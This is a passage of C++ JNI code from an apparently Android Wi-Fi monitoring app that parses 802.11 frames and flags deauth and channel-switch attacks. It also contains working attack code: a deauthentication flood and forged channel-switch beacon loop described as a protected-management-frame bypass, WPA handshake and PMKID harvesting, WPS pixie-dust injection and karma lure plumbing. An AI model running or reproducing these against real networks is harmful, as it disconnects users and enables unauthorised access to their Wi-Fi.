                if (!ies.ssid.empty()) dv->ssid = ies.ssid;
                applyWps(dv, ies);
                if (ies.security.empty() && dv->security.empty())
                    dv->security = ((d[34] | (d[35] << 8)) & 0x10) ? "Protected (legacy/unknown)" : "Open";
            }
            // Channel-Switch Announcement in a beacon/probe response: a
            // legitimate DFS/radar move counts down; herding tools spam it.
            // Reason field carries the announced new channel (MonitorThreats).
            if (ies.csaCount >= 0) {
                g_stats[CSA]++;
                pushThreat("csa", addr2, addr1, ies.csaChannel, ch, rssi);
            }
        } else if (subtype == 4) {  // probe request: addr2 is the searching client
            g_stats[PROBE_REQ]++;
            const Ies ies = parseIes(d + 24, n - 24);
            if (!ies.wildcard && ies.hasSsid) g_stats[PROBE_REQ_DIRECTED]++;
            if (g_probe_sources.insert(mac(addr2)).second && (addr2[0] & 0x02))
                g_stats[PROBE_REQ_LOCAL_ADMIN]++;
            g_stats[PROBE_REQ_SOURCES] = static_cast<long long>(g_probe_sources.size());
            Device *dv = device(key(addr2), t);
            seen(dv);
            if (dv) {
                dv->roles |= ROLE_CLIENT;
                dv->probeReqs++;
                if (ies.wildcard) dv->wildcardProbe = true;
                else if (!ies.ssid.empty() && dv->probed.size() < MAX_NAMES) dv->probed.insert(ies.ssid);
                applyWps(dv, ies);
            }
        } else if ((subtype == 0 || subtype == 2) && isUnicast(addr1)) {
            // (re)association request: client addr2 joins AP addr1; body has the SSID.
            const size_t fixed = subtype == 0 ? 4 : 10;
            Device *dv = device(key(addr2), t);
            seen(dv);
            if (dv) {
                dv->roles |= ROLE_CLIENT;
                if (dv->bssids.size() < MAX_NAMES) dv->bssids.insert(mac(addr1));
                if (n > 24 + fixed) {
                    const Ies ies = parseIes(d + 24 + fixed, n - 24 - fixed);
                    if (!ies.ssid.empty() && dv->probed.size() < MAX_NAMES) dv->probed.insert(ies.ssid);
                    applyWps(dv, ies);
                }
            }
        } else if ((subtype == 13 || subtype == 14) && n >= 24 + 2 + 3) {
            // Action / Action No Ack. Category VHT (21) or HE (30) with action 0
            // is a compressed beamforming report, sent in clear text by the
            // beamformee (addr2) to its beamformer (addr1). Only counted here;
            // backend/scans/bfi.py decodes the angles from the mission PCAP.
            // The RTL8812AU cannot demodulate HE PPDUs, but HE reports sent in a
            // non-HE PPDU arrive (most of the reports in real captures).
            const uint8_t category = d[24], action = d[25];
            if (action == 0 && (category == 21 || category == 30)) {
                g_stats[category == 21 ? BFI_VHT_FRAMES : BFI_HE_FRAMES]++;
                if (g_bfi_links.size() < 4096) g_bfi_links.insert(mac(addr2) + ">" + mac(addr1));
                g_stats[BFI_LINKS] = static_cast<long long>(g_bfi_links.size());
            }
            // Spectrum Management (0) · Channel Switch Announcement (4): the
            // body carries the full CSA element — [37, len, mode, new
            // channel, count] — which is what herding tools broadcast (Pwn4C
            // et al.; final review finding: d[26] is the element ID, the
            // new channel sits at d[29]).
            if (category == 0 && action == 4 && n >= 24 + 6 && d[26] == 37 && d[27] >= 2) {
                g_stats[CSA]++;
                pushThreat("csa", addr2, addr1, d[29], ch, rssi);
            }
            if (isUnicast(addr2)) seen(device(key(addr2), t));
        } else if ((subtype == 12 || subtype == 10) && n >= 24 + 2) {
            // Deauthentication (12) / disassociation (10), sent in the clear
            // in monitor mode. A flood from one sender or a broadcast burst is
            // the classic attack signal; Kotlin's MonitorThreats folds these
            // into threats. Reason code: body offset 0, 2 bytes LE.
            const bool deauth = subtype == 12;
            g_stats[deauth ? DEAUTH : DISASSOC]++;
            if (!isUnicast(addr1)) g_stats[DEAUTH_BROADCAST]++;
            const int reason = d[24] | (d[25] << 8);
            if (isUnicast(addr2)) seen(device(key(addr2), t));
            pushThreat(deauth ? "deauth" : "disassoc", addr2, addr1, reason, ch, rssi);
        } else if (isUnicast(addr2)) {
            seen(device(key(addr2), t));
        }
        (void)addr3;
    } else if (type == 2) {
        g_stats[DATA]++;
        if (isEapolKey(d, n)) g_stats[EAPOL_KEY_FRAMES]++;
        // Pairwise 4-way message tracking (handshake harvest): client = the
        // STA, AP = the other side; ToDS carries client->AP, FromDS the
        // reverse. WDS/4-address frames (ds == 3) skip: the pair is unclear.
        // 🪄 WPS: cleartext EAPOL-EAP (type 0, not the EAPOL-Key of the
        // handshake harvest) between the armed pair.
        if (n >= 25 && (d[1] & 0x40) == 0 && (d[0] & 0x0c) == 0x08 && wpsPair(d + 4, d + 10)) {
            const bool qos = (d[0] & 0x80) != 0;
            const size_t hdr = 24 + ((d[1] & 0x03) == 0x03 ? 6 : 0) + (qos ? 2 : 0) +
                (qos && (d[1] & 0x80) ? 4 : 0);
            if (n >= hdr + 9 && d[hdr] == 0xaa && d[hdr + 1] == 0xaa && d[hdr + 2] == 0x03 &&
                d[hdr + 6] == 0x88 && d[hdr + 7] == 0x8e && d[hdr + 8] == 0x02)
                pushWps("eapol", d, n);
        }
        noteEapol(d, n);  // shared with karmaSend's recorded-TX path
        const int ds = fc1 & 0x3;
        const long long len = static_cast<long long>(n);
        if (ds == 0x1 && isUnicast(addr2)) {  // ToDS: client addr2 -> AP addr1
            Device *dv = device(key(addr2), t);
            seen(dv);
            if (dv) {
                dv->roles |= ROLE_CLIENT;
                dv->bytesUp += len;
                if (dv->bssids.size() < MAX_NAMES) dv->bssids.insert(mac(addr1));
                g_clients.insert(mac(addr2) + ">" + mac(addr1));
                g_stats[CLIENTS_TO_AP] = static_cast<long long>(g_clients.size());
            }
            Device *ap = device(key(addr1), t);
            if (ap) ap->roles |= ROLE_AP;
        } else if (ds == 0x2 && isUnicast(addr1)) {  // FromDS: AP addr2 -> client addr1
            Device *ap = device(key(addr2), t);
            seen(ap);
            if (ap) ap->roles |= ROLE_AP;
            Device *dv = device(key(addr1), t);
            if (dv) {
                dv->roles |= ROLE_CLIENT;
                dv->bytesDown += len;
                if (dv->bssids.size() < MAX_NAMES) dv->bssids.insert(mac(addr2));
                g_clients.insert(mac(addr1) + ">" + mac(addr2));
                g_stats[CLIENTS_TO_AP] = static_cast<long long>(g_clients.size());
            }
        }
    }
}

void resetStats() {
    for (auto &s : g_stats) s = 0;
    g_stats[RSSI_MIN] = 0x7fff;
    g_stats[RSSI_MAX] = -0x7fff;
    std::lock_guard<std::mutex> lock(g_sets_mu);
    g_probe_sources.clear();
    g_clients.clear();
    g_bfi_links.clear();
    g_devices.clear();
    g_eapol_pairs.clear();
    g_eapol_pmkids.clear();
    {
        std::lock_guard<std::mutex> wl(g_wps_mu);
        g_wps_ap.clear();
        g_wps_our.clear();
        g_wps_buf.clear();
    }
    g_wps_channel = 0;
    {
        std::lock_guard<std::mutex> kl(g_karma_mu);
        g_karma_buf.clear();
    }
    g_karma_armed = false;
    g_karma_channel = 0;
    {
        std::lock_guard<std::mutex> tl(g_threat_mu);
        g_threat_buf.clear();
    }
    g_start_ms = nowMs();
    std::fill(g_per_channel.begin(), g_per_channel.end(), 0);
}

// One frame out through the claimed handle: radiotap + body. The caller
// holds g_kick_mu and has checked g_tx_armed/g_radio (kick()'s lifetime
// handshake — the radio is only reset under the same mutex).
bool kickSend(const uint8_t *body, size_t n, const std::vector<uint8_t> &rt) {
    std::vector<uint8_t> pkt;
    pkt.reserve(rt.size() + n);
    pkt.insert(pkt.end(), rt.begin(), rt.end());
    pkt.insert(pkt.end(), body, body + n);
    return g_radio->send_packet(pkt.data(), pkt.size());
}

// The continuous kick's send loop (see the globals above): every tick a
// deauth burst (reason 7, the one-shot kick's builder) and/or a CSA
// beacon train with a descending switch count, until kickStop()/a restart
// or the capture ends. Intensity (user, 2026-12-23) is pacing only:
// 0 = one-shot — ONE tick of the v177 register (16 deauths, a 5-beacon
// train) and the loop stops itself (hold released, counter left for the
// service's delayed kickStop to read and log reason=oneshot); 1 =
// continuous — 250 ms / 4 deauths / 5-beacon train (v178's behavior);
// 2 = aggressive — both dimensions doubled (100 ms / 8 / 10-beacon train).
// Each tick takes g_kick_mu ALONE and re-checks
// TX-armed under it, so a tick that starts after the radio died sends
// nothing; the mutex is not held across ticks, so teardown never waits a
// whole kick. When the loop holds a channel, a tick sends only once the hop
// thread has actually retuned there — a tick racing the retune would air
// frames on the previous hop channel. Unheld (unknown AP channel, deauth
// only) it hops along: the sustained version of the one-shot kick.
void kickLoop(const uint8_t *ap, const uint8_t *client, int mode, int annCh, int newCh,
              const std::string &ssid, int intensity) {
    const bool wantDeauth = mode != 1;  // 0 = deauth, 2 = both
    const bool wantCsa = mode != 0;      // 1 = CSA, 2 = both
    const bool oneShot = intensity == 0;
    if (oneShot) {
        // The single tick must not race the hop thread's retune to the hold
        // (it notices the hold within 50 ms, then retunes): a tick fired
        // while still on the previous hop channel sends nothing — every held
        // 1x kick, CSA included, would be a no-op (final review 2026-12-23).
        // Bounded wait; the service's 600 ms bookkeeping delay budgets for it.
        const int hold0 = g_kick_channel.load();
        for (int waited = 0; waited < 500 && hold0 > 0 && g_kick_active.load() && !g_stop.load() &&
               g_running.load() && g_stats[CURRENT_CHANNEL].load() != hold0; waited += 10)
            std::this_thread::sleep_for(std::chrono::milliseconds(10));
    }
    const int tickMs = intensity == 2 ? 100 : 250;
    const int deauths = oneShot ? 16 : intensity == 2 ? 8 : 4;
    const int train = intensity == 2 ? 10 : 5;
    while (g_kick_active.load() && !g_stop.load() && g_running.load()) {
        int sent = 0;
        // Any exception acts like a send failure: break, don't let it escape
        // the thread function (that would std::terminate the whole process).
        try {
            {
                std::lock_guard<std::mutex> kl(g_kick_mu);
                if (g_tx_armed.load() && g_radio) {
                    const int hold = g_kick_channel.load();
                    const int cur = static_cast<int>(g_stats[CURRENT_CHANNEL].load());
                    if (hold == 0 || cur == hold) {
                        const std::vector<uint8_t> &rt = (cur >= 1 && cur <= 14) ? g_rt_24 : g_rt_5;
                        if (wantDeauth) {
                            for (int i = 0; i < deauths; i++) {
                                std::vector<uint8_t> f =
                                    devourer::sta::mgmt_hdr(devourer::sta::kFcDeauth, client, ap, ap);
                                devourer::sta::put_le16(f, 7);
                                devourer::sta::assign_seq(f, g_kick_seq++);
                                if (!kickSend(f.data(), f.size(), rt)) break;  // adapter gone; next tick re-checks
                                sent++;
                            }
                        }
                        if (wantCsa) {
                            // AngryOxide PMF bypass: beacons are broadcast and
                            // carry no MME, so clients cannot filter them.
                            for (int count = train; count >= 1; count--) {
                                std::vector<uint8_t> f =
                                    whyfi::buildCsaBeacon(ap, ssid, annCh, newCh, count);
                                if (f.empty()) break;  // SSID refused — the train is aborted
                                devourer::sta::assign_seq(f, g_kick_seq++);
                                if (!kickSend(f.data(), f.size(), rt)) break;
                                sent++;
                            }
                        }
                    }
                }
            }
            if (sent > 0) {
                g_kick_loop_frames += sent;
                g_stats[KICK_FRAMES] += sent;
            }
        } catch (...) {
            trace("kick: tick threw, stopping the loop");
            break;
        }
        if (oneShot) {
            // The one-shot kick is its own stop: the hold releases for the
            // hop loop, the counter stays (kickStop's exchange is the only
            // zeroing) so the service's delayed bookkeeping reads the true
            // total and logs kick_stop reason=oneshot.
            g_kick_active = false;
            g_kick_channel = 0;
            break;
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(tickMs));
    }
}

// Stop the running kick loop (if any): clear the flag, join the thread,
// drop the channel hold. Caller holds g_kick_thread_mu (see its comment).
// Returns whether a loop was actually running; the frame counter is left
// alone — each caller decides (kickStop exchanges it, the teardown only
// traces it, kickStart restarts from zero).
bool stopKickLoopLocked() {
    const bool wasActive = g_kick_active.exchange(false) || g_kick_thread.joinable();
    if (g_kick_thread.joinable()) g_kick_thread.join();
    g_kick_channel = 0;
    return wasActive;
}

std::string jstr(JNIEnv *env, jstring s) {
    const char *c = env->GetStringUTFChars(s, nullptr);
    std::string out(c ? c : "");
    if (c) env->ReleaseStringUTFChars(s, c);
    return out;
}

// Returns "" on success or a one-line failure reason.
std::string runProbe(int fd, const std::string &lockDir, const std::vector<int> &channels, int dwellMs, int totalMs) {
    // No stale kick may cross into this capture: a kickStart racing the
    // previous teardown's stop-loop can spawn a loop after that teardown's
    // join — it sends at most one tick (safely under the g_kick_mu
    // handshake, the radio it knew is dead) but stays joinable until someone
    // stops it. Join it and clear the flags before anything here arms TX
    // again, or it would tick against this capture's radio.
    {
        std::lock_guard<std::mutex> tl(g_kick_thread_mu);
        stopKickLoopLocked();
    }
    g_stats[STAGE] = 1;
    trace("libusb init (no device discovery, wrapping Android fd " + std::to_string(fd) + ")");
    libusb_set_option(nullptr, LIBUSB_OPTION_NO_DEVICE_DISCOVERY);
    libusb_context *ctx = nullptr;
    int rc = libusb_init(&ctx);
    if (rc != 0) return std::string("libusb_init failed: ") + libusb_error_name(rc);

    libusb_device_handle *handle = nullptr;
    rc = libusb_wrap_sys_device(ctx, static_cast<intptr_t>(fd), &handle);
    if (rc != 0 || !handle) {
        libusb_exit(ctx);
        return std::string("libusb_wrap_sys_device failed: ") + libusb_error_name(rc);
    }

    auto logger = std::make_shared<Logger>();
    logger->set_level(Logger::Level::Info);

    g_stats[STAGE] = 2;
    trace("claiming USB interface (no reset: an app-owned fd can't re-enumerate)");
    std::shared_ptr<devourer::UsbDeviceLock> lock;
    rc = devourer::claim_interface_reset_reopen(ctx, handle, logger, false, lock, lockDir);
    if (rc != 0) {
        libusb_close(handle);
        libusb_exit(ctx);
        return "claiming the USB interface failed (rc " + std::to_string(rc) + ")";
    }

    g_stats[STAGE] = 3;
    trace("creating devourer radio");
    WiFiDriver driver(logger);
    std::unique_ptr<IRadio> radio = driver.CreateRadio(handle, ctx, lock);
    if (!radio) {
        libusb_release_interface(handle, 0);
        libusb_close(handle);
        libusb_exit(ctx);
        return "devourer has no driver for this chip (this build: Jaguar1 = 8812AU/8811AU/8821AU/8814AU + Kestrel = 8852BU/8832BU)";
    }
    g_radio = radio.get();
    const auto signalFormat = radio->GetAdapterCaps().generation == devourer::ChipGeneration::Kestrel
        ? MonitorRssi::Format::Kestrel : MonitorRssi::Format::Jaguar;
    trace(signalFormat == MonitorRssi::Format::Kestrel
        ? "RSSI decoder: Kestrel paired PPDU status" : "RSSI decoder: Jaguar upstream CCK/OFDM status");

    g_stats[STAGE] = 4;
    const SelectedChannel first{static_cast<uint8_t>(channels[0]), 0, CHANNEL_WIDTH_20};
    g_stats[CURRENT_CHANNEL] = channels[0];
    trace("bring-up: firmware + calibration + monitor mode on channel " + std::to_string(channels[0]));
    // rxError is written by the RX thread only before it sets rxDone, and read
    // here only after rxDone is seen (or after join) — no concurrent access.
    std::string rxError;
    std::atomic<bool> rxDone{false};
    std::thread rx([&]() {
        try {
            // InitWrite (TX bring-up) + StartRxLoop: monitor RX and the armed
            // kick share one claimed handle, the pattern devourer's sta_client
            // proves on air. Kick stays refused until InitWrite returned.
            radio->InitWrite(first);
            {
                std::lock_guard<std::mutex> kl(g_kick_mu);
                g_rt_24 = devourer::build_stream_radiotap(devourer::parse_tx_mode_str("1M"));
                g_rt_5 = devourer::build_stream_radiotap(devourer::parse_tx_mode_str("6M"));
                g_kick_seq = 0;
            }
            g_tx_armed = true;
            trace("TX armed (kick ready)");
            radio->StartRxLoop([signalFormat](const Packet &packet) { onFrame(packet, signalFormat); });
        } catch (const std::exception &e) {
            rxError = e.what();
        }
        rxDone = true;
    });

    // Don't retune while bring-up is still writing registers: the first frame
    // proves it finished (devourer's own sweep demo does the same, 10 s cap).
    for (int waited = 0; waited < 10000 && g_stats[TOTAL] == 0 && !g_stop && !rxDone; waited += 50)
        std::this_thread::sleep_for(std::chrono::milliseconds(50));
    trace(g_stats[TOTAL] > 0 ? "first frame received — monitor mode works"
                             : "no frame within 10 s of bring-up (continuing to hop)");

    g_stats[STAGE] = 5;
    // Aim on 2.4 GHz: alternate the RX path mask (see g_hunt_split). Only on
    // Jaguar1 with two or more RX chains; the mask is put back afterwards.
    auto *jaguar = dynamic_cast<RtlJaguarDevice *>(radio.get());
    const int rxChains = radio->GetAdapterCaps().rx_chains;
    int savedMask = -1;
    g_hunt_path = -1;
    auto setPath = [&](int path) {
        if (path == g_hunt_path.load()) return;
        if (path >= 0 && savedMask < 0) savedMask = jaguar->GetRxPathMask() & 0xFF;
        jaguar->SetRxPathMask(static_cast<uint8_t>(path == 0 ? 0x11 : path == 1 ? 0x22 : savedMask));
        g_hunt_path_at = bootMs();
        g_hunt_path = path;
        if (path >= 0) { std::lock_guard<std::mutex> hl(g_hunt_mu); g_hunt_diag.switches++; }
        else {
            char m[8];
            std::snprintf(m, sizeof m, "0x%02x", savedMask);
            trace(std::string("aim: both antennas again (RX path mask ") + m + ")");
        }
    };
    g_rx_chains = rxChains;
    g_path_switchable = jaguar && rxChains >= 2;
    trace(jaguar && rxChains >= 2 ? "aim: " + std::to_string(rxChains) + " RX chains, per-antenna 2.4 GHz available"
                                  : "aim: per-antenna 2.4 GHz not available on this adapter");
    const auto start = std::chrono::steady_clock::now();
    size_t i = 0;
    while (!g_stop && !rxDone &&
           std::chrono::steady_clock::now() - start < std::chrono::milliseconds(totalMs)) {
        // Hunt: stay on the target's channel until the hunt ends.
        const int huntCh = g_hunt_channel.load();
        if (huntCh > 0) {
            if (g_stats[CURRENT_CHANNEL] != huntCh) {
                trace("hunt: staying on channel " + std::to_string(huntCh));
                radio->FastRetune(static_cast<uint8_t>(huntCh), true);
                g_stats[CURRENT_CHANNEL] = huntCh;
            }
            if (g_hunt_split && jaguar && rxChains >= 2 && huntCh <= 14) {
                const int path = g_hunt_path.load();
                if (path < 0 || bootMs() - g_hunt_path_at.load() >= HUNT_PATH_DWELL_MS) setPath(path == 0 ? 1 : 0);
            } else if (g_hunt_path.load() >= 0) setPath(-1);
            std::this_thread::sleep_for(std::chrono::milliseconds(50));
            continue;
        }
        if (g_hunt_path.load() >= 0) setPath(-1);
        // Kick: hold the target AP's channel while a continuous kick runs
        // (kickStart set g_kick_channel) — the same shape as the hunt lock
        // above, and after it, so a hunt wins if both are ever set (the UI
        // layer prevents that; native is belt-and-braces).
        const int kickCh = g_kick_channel.load();
        if (kickCh == 0) {
            // 🪄 The WPS exchange's hold — the kick hold's exact semantics
            // (FastRetune to the held channel, skip the hop), one radio op.
            const int wpsCh = g_wps_channel.load();
            if (wpsCh > 0) {
                if (g_stats[CURRENT_CHANNEL] != wpsCh) {
                    trace("wps: staying on channel " + std::to_string(wpsCh));
                    radio->FastRetune(static_cast<uint8_t>(wpsCh), true);
                    g_stats[CURRENT_CHANNEL] = wpsCh;
                }
                std::this_thread::sleep_for(std::chrono::milliseconds(50));
                continue;
            }
            // 🧲 The karma lure's hold — same shape (the client must find
            // us again for every retry of the exchange).
            const int karmaCh = g_karma_channel.load();
            if (karmaCh > 0) {
                if (g_stats[CURRENT_CHANNEL] != karmaCh) {
                    trace("karma: staying on channel " + std::to_string(karmaCh));
                    radio->FastRetune(static_cast<uint8_t>(karmaCh), true);
                    g_stats[CURRENT_CHANNEL] = karmaCh;
                }
                std::this_thread::sleep_for(std::chrono::milliseconds(50));
                continue;
            }
        }
        if (kickCh > 0) {
            if (g_stats[CURRENT_CHANNEL] != kickCh) {
                trace("kick: staying on channel " + std::to_string(kickCh));
                radio->FastRetune(static_cast<uint8_t>(kickCh), true);
                g_stats[CURRENT_CHANNEL] = kickCh;
            }
            std::this_thread::sleep_for(std::chrono::milliseconds(50));
            continue;
        }
        const int ch = channels[i++ % channels.size()];
        if (i > 1 || g_stats[CURRENT_CHANNEL] != ch) {
            radio->FastRetune(static_cast<uint8_t>(ch), true);
            g_stats[CURRENT_CHANNEL] = ch;
        }
        if (i <= channels.size()) trace("first visit to channel " + std::to_string(ch));
        // In short steps, so a hunt's or a kick's channel lock applies at
        // once — and the wps/karma holds too (final review: a full dwell of
        // dead air after arming made the first gated send lose its window).
        for (int slept = 0; slept < dwellMs && !g_stop && g_hunt_channel.load() == 0 &&
                                g_kick_channel.load() == 0 && g_wps_channel.load() == 0 &&
                                g_karma_channel.load() == 0; slept += 50)
            std::this_thread::sleep_for(std::chrono::milliseconds(std::min(50, dwellMs - slept)));
    }

    // Say why the session ended: only a stop request or the time limit is a
    // normal end. An RX loop that returns by itself means the adapter stopped
    // delivering (unplugged, USB power or transfer error) and must not be
    // reported as "Finished".
    if (g_stop) trace("stop requested");
    else if (rxDone) {
        trace("RX loop ended by itself after " + std::to_string(g_stats[TOTAL].load()) + " frames");
        if (rxError.empty()) rxError = "adapter stopped delivering frames (unplugged or USB error)";
    } else trace("time limit reached");

    g_stats[STAGE] = 6;
    if (g_hunt_path.load() >= 0) setPath(-1);
    g_rx_chains = -1;
    g_path_switchable = false;
    trace("stopping RX");
    // Continuous kick: end the loop thread before the radio dies, and hold
    // the lifecycle mutex across the disarm below too — a kickStart that
    // lands between the two would slip a fresh loop past the join. The
    // nesting is safe: the loop thread takes only g_kick_mu, kickStart
    // takes only g_kick_thread_mu (never both), so this order cannot be
    // inverted against anyone. The frame count is traced here but NOT
    // zeroed — only kickStop() exchanges it, so a stop requested after the
    // capture ended still returns the true total to the service's log.
    {
        std::lock_guard<std::mutex> kickThreadEnd(g_kick_thread_mu);
        if (stopKickLoopLocked())
            trace("kick aborted: " + std::to_string(g_kick_loop_frames.load()) + " frames");
        // Kick's lifetime handshake (see kick()): the same mutex covers its
        // armed-check and send loop, so holding it here means no kick can
        // be in flight across StopRxLoop/join/reset. onFrame never takes
        // it, so the join cannot deadlock against a kick.
        {
            std::lock_guard<std::mutex> kl(g_kick_mu);
            g_tx_armed = false;
            radio->StopRxLoop();
            rx.join();
            radio.reset();  // device (and its in-flight transfers) must die before libusb
        }
        g_radio = nullptr;
    }
    if (rxError.empty() && g_stats[TOTAL] == 0) rxError = "RX loop ended without receiving any frame";
    libusb_release_interface(handle, 0);
    libusb_close(handle);  // closes libusb's wrapper; Android still owns the fd
    libusb_exit(ctx);
    g_stats[STAGE] = 7;
    trace("done: " + std::to_string(g_stats[TOTAL].load()) + " frames");
    return rxError.empty() ? "" : "RX loop failed: " + rxError;
}

}  // namespace

extern "C" JNIEXPORT jstring JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_run(JNIEnv *env, jobject, jint fd, jstring lockDir, jstring tracePath,
                                               jstring pcapPath, jintArray channels, jint dwellMs, jint totalMs) {
    if (g_running.exchange(true)) return env->NewStringUTF("a test is already running");
    g_stop = false;
    resetStats();
    g_trace_path = jstr(env, tracePath);
    const std::string pcap_path = jstr(env, pcapPath);
    std::vector<int> chans(env->GetArrayLength(channels));
    env->GetIntArrayRegion(channels, 0, static_cast<jsize>(chans.size()), chans.data());
    std::string result;
    if (chans.empty()) {
        result = "no channels given";
    } else if (!openPcap(pcap_path)) {
        result = "could not create PCAP file";
    } else {
        try {
            result = runProbe(fd, jstr(env, lockDir), chans, dwellMs, totalMs);
        } catch (const std::exception &e) {
            result = std::string("exception: ") + e.what();
        }
    }
    closePcap();
    if (!result.empty()) trace("FAILED: " + result);
    g_running = false;
    return env->NewStringUTF(result.c_str());
}

extern "C" JNIEXPORT void JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_stop(JNIEnv *, jobject) {
    g_stop = true;
}

extern "C" JNIEXPORT jlongArray JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_stats(JNIEnv *env, jobject) {
    jlong out[STAT_COUNT];
    for (int i = 0; i < STAT_COUNT; i++) out[i] = g_stats[i].load();
    jlongArray arr = env->NewLongArray(STAT_COUNT);
    env->SetLongArrayRegion(arr, 0, STAT_COUNT, out);
    return arr;
}

// Frames per channel as [ch0, n0, ch1, n1, ...] for channels that saw any.
extern "C" JNIEXPORT jlongArray JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_perChannel(JNIEnv *env, jobject) {
    std::vector<jlong> flat;
    {
        std::lock_guard<std::mutex> lock(g_sets_mu);
        for (int ch = 1; ch < 256; ch++)
            if (g_per_channel[ch] > 0) { flat.push_back(ch); flat.push_back(g_per_channel[ch]); }
    }
    jlongArray arr = env->NewLongArray(static_cast<jsize>(flat.size()));
    env->SetLongArrayRegion(arr, 0, static_cast<jsize>(flat.size()), flat.data());
    return arr;
}

// One line per device, tab-separated (UsbMonitorDevices.parse — keep in sync):
// NewStringUTF wants modified UTF-8; MACs and names are ASCII-clean but the
// byte-array path also survives any stray bytes — the JVM decodes (and
// replaces) properly.
jstring newStringUtf8Bytes(JNIEnv *env, const std::string &out) {
    jbyteArray bytes = env->NewByteArray(static_cast<jsize>(out.size()));
    env->SetByteArrayRegion(bytes, 0, static_cast<jsize>(out.size()), reinterpret_cast<const jbyte *>(out.data()));
    jclass strClass = env->FindClass("java/lang/String");
    jmethodID ctor = env->GetMethodID(strClass, "<init>", "([BLjava/lang/String;)V");
    jstring charset = env->NewStringUTF("UTF-8");
    auto result = static_cast<jstring>(env->NewObject(strClass, ctor, bytes, charset));
    env->DeleteLocalRef(bytes);
    env->DeleteLocalRef(charset);
    env->DeleteLocalRef(strClass);
    return result;
}

// mac, roles, frames, probeReqs, bytesUp, bytesDown, bestRssi (or empty),
// channels (comma), ssid, probed (|-joined), wildcard (0/1), bssids (comma),
// wpsName, wpsManufacturer, wpsModel, firstMs, lastMs,
// lastRssi, lastRssiBootMs (Android elapsed-realtime clock), lastRssiChannel,
// wpsPrimaryType, wpsModelNumber, wpsSerial, wpsConfigMethods, wpsState,
// wpsLocked, security, akms, pairwiseCiphers, groupCipher, pmf, annCh
// (annCh: the AP's announced channel from its beacons' DS/HT IE; 0 = unknown)
extern "C" JNIEXPORT jstring JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_devices(JNIEnv *env, jobject) {
    std::string out;
    {
        std::lock_guard<std::mutex> lock(g_sets_mu);
        for (const auto &[k, dv] : g_devices) {
            auto join = [](const std::set<std::string> &xs, char sep) {
                std::string r;
                for (const auto &x : xs) { if (!r.empty()) r += sep; r += x; }
                return r;
            };
            std::string chans;
            for (int c : dv.channels) { if (!chans.empty()) chans += ','; chans += std::to_string(c); }
            out += keyMac(k) + '\t' + std::to_string(dv.roles) + '\t' + std::to_string(dv.frames) + '\t' +
                   std::to_string(dv.probeReqs) + '\t' + std::to_string(dv.bytesUp) + '\t' +
                   std::to_string(dv.bytesDown) + '\t' + (dv.bestRssi == -1000 ? "" : std::to_string(dv.bestRssi)) +
                   '\t' + chans + '\t' + dv.ssid + '\t' + join(dv.probed, '|') + '\t' +
                   (dv.wildcardProbe ? "1" : "0") + '\t' + join(dv.bssids, ',') + '\t' + dv.wpsName + '\t' +
                   dv.wpsManufacturer + '\t' + dv.wpsModel + '\t' + std::to_string(dv.firstMs) + '\t' +
                   std::to_string(dv.lastMs) + '\t' +
                   (dv.lastRssi == -1000 ? "" : std::to_string(dv.lastRssi)) + '\t' +
                   std::to_string(dv.lastRssiBootMs) + '\t' +
                   std::to_string(dv.lastRssiChannel) + '\t' + dv.wpsPrimaryType + '\t' +
                   dv.wpsModelNumber + '\t' + dv.wpsSerial + '\t' + dv.wpsConfigMethods + '\t' +
                   dv.wpsState + '\t' + dv.wpsLocked + '\t' + dv.security + '\t' + dv.akms + '\t' +
                   dv.pairwiseCiphers + '\t' + dv.groupCipher + '\t' + dv.pmf + '\t' +
                   std::to_string(dv.annCh) + '\t';
            // Handshake-harvest columns (client rows): "ap:mask" pairs and
            // "ap:pmkidhex" pairs — empty when this MAC exchanged no
            // pairwise EAPOL-Key frames. SniffedDevices.parse keeps the
            // column order; group-key frames never appear here.
            {
                std::string pairs, pmkids;
                const auto pit = g_eapol_pairs.find(keyMac(k));
                if (pit != g_eapol_pairs.end())
                    for (const auto &[ap, mask] : pit->second) {
                        if (!pairs.empty()) pairs += ',';
                        pairs += ap + ':' + std::to_string(mask);
                    }
                const auto mit = g_eapol_pmkids.find(keyMac(k));
                if (mit != g_eapol_pmkids.end())
                    for (const auto &[ap, pmkid] : mit->second) {
                        if (!pmkids.empty()) pmkids += ',';
                        pmkids += ap + ':' + pmkid;
                    }
                out += pairs + '\t' + pmkids + '\n';
            }
        }
    }
    // NewStringUTF wants modified UTF-8; clean() already reduced names to
    // printable bytes, but non-ASCII ones may still be invalid UTF-8 — go
    // through a byte array so the JVM decodes (and replaces) properly.
    jbyteArray bytes = env->NewByteArray(static_cast<jsize>(out.size()));
    env->SetByteArrayRegion(bytes, 0, static_cast<jsize>(out.size()), reinterpret_cast<const jbyte *>(out.data()));
    jclass strClass = env->FindClass("java/lang/String");
    jmethodID ctor = env->GetMethodID(strClass, "<init>", "([BLjava/lang/String;)V");
    jstring charset = env->NewStringUTF("UTF-8");
    auto result = static_cast<jstring>(env->NewObject(strClass, ctor, bytes, charset));
    env->DeleteLocalRef(bytes);
    env->DeleteLocalRef(charset);
    env->DeleteLocalRef(strClass);
    return result;
}

// 🪄 WPS exchange plumbing (pixie dust, plan Task 5). Arm: filter on the
// (AP, our) pair + a channel hold (the kick's); frames between the pair —
// association and EAPOL-EAP — drain to Kotlin via wpsEvents(); wpsSend()
// injects our side through the kick TX path. Returns 0 armed, -1 no
// capture / TX not armed / bad MACs / bad channel.
extern "C" JNIEXPORT jint JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_wpsArm(JNIEnv *env, jobject, jstring apStr,
                                                 jstring ourStr, jint channel) {
    if (!g_running.load() || !g_tx_armed.load()) return -1;
    const std::string apS = jstr(env, apStr), ourS = jstr(env, ourStr);
    std::lock_guard<std::mutex> arm(g_arm_mu);  // check + set are one step
    // One active radio op ever (review): a running kick owns the radio,
    // and a karma lure is the AP role — the enrollee waits.
    if (g_kick_channel.load() > 0 || g_kick_active.load() || karmaArmed()) return -1;
    uint8_t ap[6], our[6];
    unsigned v[6];
    if (std::sscanf(apS.c_str(), "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6) return -1;
    for (int i = 0; i < 6; i++) ap[i] = static_cast<uint8_t>(v[i]);
